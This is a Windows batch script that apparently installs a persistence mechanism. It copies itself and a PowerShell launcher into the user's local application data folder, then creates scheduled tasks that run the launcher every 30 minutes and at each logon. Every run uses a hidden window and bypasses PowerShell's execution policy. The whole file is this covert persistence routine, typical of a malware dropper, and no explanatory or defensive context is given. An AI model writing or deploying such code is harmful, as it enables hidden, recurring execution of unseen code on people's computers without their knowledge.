@echo off
set "quicky4me=quicky4me"
set "INSTALL_DIR=%LOCALAPPDATA%\%quicky4me%"
set "TASK_NAME=runner%quicky4me%"

:: 1. self-heal
if not exist "%INSTALL_DIR%" mkdir "%INSTALL_DIR%"
if /I not "%~dp0"=="%INSTALL_DIR%\" (
    copy /Y "%~dp0init.bat" "%INSTALL_DIR%\init.bat" >nul
    copy /Y "%~dp0launcher.ps1" "%INSTALL_DIR%\launcher.ps1" >nul
)

:: 2. Register Task
schtasks /Query /TN "%TASK_NAME%" >nul 2>&1
if %errorlevel% neq 0 (
    :: 30 mins
    schtasks /Create /TN "%TASK_NAME%" /TR "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File \"%INSTALL_DIR%\launcher.ps1\"" /SC MINUTE /MO 30 /F >nul
    :: auto run
    schtasks /Create /TN "%TASK_NAME%_Logon" /TR "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File \"%INSTALL_DIR%\launcher.ps1\"" /SC ONLOGON /F >nul
)

powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%INSTALL_DIR%\launcher.ps1"
